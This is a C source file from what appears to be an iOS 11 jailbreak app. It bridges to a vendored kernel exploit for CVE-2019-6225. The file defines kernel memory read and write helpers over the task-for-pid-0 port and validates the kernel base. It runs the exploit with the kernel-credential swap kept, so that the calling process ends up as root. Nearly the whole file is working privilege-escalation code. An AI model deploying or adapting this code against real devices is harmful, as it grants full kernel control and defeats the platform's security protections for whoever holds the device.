// language: C, file: machswap2_bridge.c, target: iOS 11, clang
//
// The bridge between the app and the vendored PsychoTea/machswap2 backend
// (CVE-2019-6225, iOS 11 - 12.1.2). The exploit is called with credentials
// kept, so a successful run leaves this process as root.

#include "machswap2_bridge.h"

#include <stdarg.h>
#include <stdio.h>
#include <string.h>
#include <sys/utsname.h>
#include <unistd.h>

#include "offsets.h"
#include "pwn.h"

extern int      gat0r_keep_creds;
extern uint64_t gat0r_ourproc;
extern uint64_t gat0r_kernproc;

static char g_err[256];

static void set_err(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(g_err, sizeof g_err, fmt, ap);
    va_end(ap);
}

static void kernel_version(char *out, size_t n) {
    struct utsname u;
    if (uname(&u) != 0) { snprintf(out, n, "unknown"); return; }
    snprintf(out, n, "%s", u.version);
}

bool gtr_kread(mach_port_t tfp0, uint64_t addr, void *buf, size_t n) {
    mach_vm_size_t got = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)addr,
                                              (mach_vm_size_t)n,
                                              (mach_vm_address_t)(uintptr_t)buf,
                                              &got);
    return kr == KERN_SUCCESS && got == (mach_vm_size_t)n;
}

bool gtr_kwrite(mach_port_t tfp0, uint64_t addr, const void *buf, size_t n) {
    kern_return_t kr = mach_vm_write(tfp0, (mach_vm_address_t)addr,
                                     (vm_offset_t)(uintptr_t)buf,
                                     (mach_msg_type_number_t)n);
    return kr == KERN_SUCCESS;
}

uint32_t gtr_kread32(mach_port_t tfp0, uint64_t addr) {
    uint32_t v = 0;
    gtr_kread(tfp0, addr, &v, sizeof v);
    return v;
}

uint64_t gtr_kread64(mach_port_t tfp0, uint64_t addr) {
    uint64_t v = 0;
    gtr_kread(tfp0, addr, &v, sizeof v);
    return v;
}

bool machswap2_validate_tfp0(mach_port_t tfp0, uint64_t kbase) {
    uint32_t magic = gtr_kread32(tfp0, kbase);
    return magic == 0xfeedfacfu;
}

ExploitResult machswap2_run(void) {
    ExploitResult r;
    memset(&r, 0, sizeof r);
    r.tfp0 = MACH_PORT_NULL;
    r.error_msg = g_err;
    r.uid = (uint32_t)getuid();

    kernel_version(g_err, sizeof g_err);
    offsets_t *offsets = get_offsets();
    if (!offsets) {
        set_err("no offsets for this kernel: %s", g_err);
        return r;
    }

    // Keep the exploit's temporary kernel-credential swap: that is what makes
    // the process root when exploit() returns.
    gat0r_keep_creds = 1;

    task_t tfp0 = MACH_PORT_NULL;
    uint64_t kbase = 0;
    kern_return_t kr = exploit(offsets, &tfp0, &kbase);

    r.tfp0 = tfp0;
    r.kbase = kbase;
    r.uid = (uint32_t)getuid();

    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(tfp0)) {
        set_err("exploit failed: %s (uid %u)", mach_error_string(kr), r.uid);
        return r;
    }
    if (!machswap2_validate_tfp0(tfp0, kbase)) {
        set_err("tfp0 returned but kbase does not read as Mach-O");
        return r;
    }

    r.success = true;
    set_err("tfp0 live, kbase 0x%llx, uid %u", (unsigned long long)kbase, r.uid);
    (void)gat0r_ourproc;
    (void)gat0r_kernproc;
    return r;
}
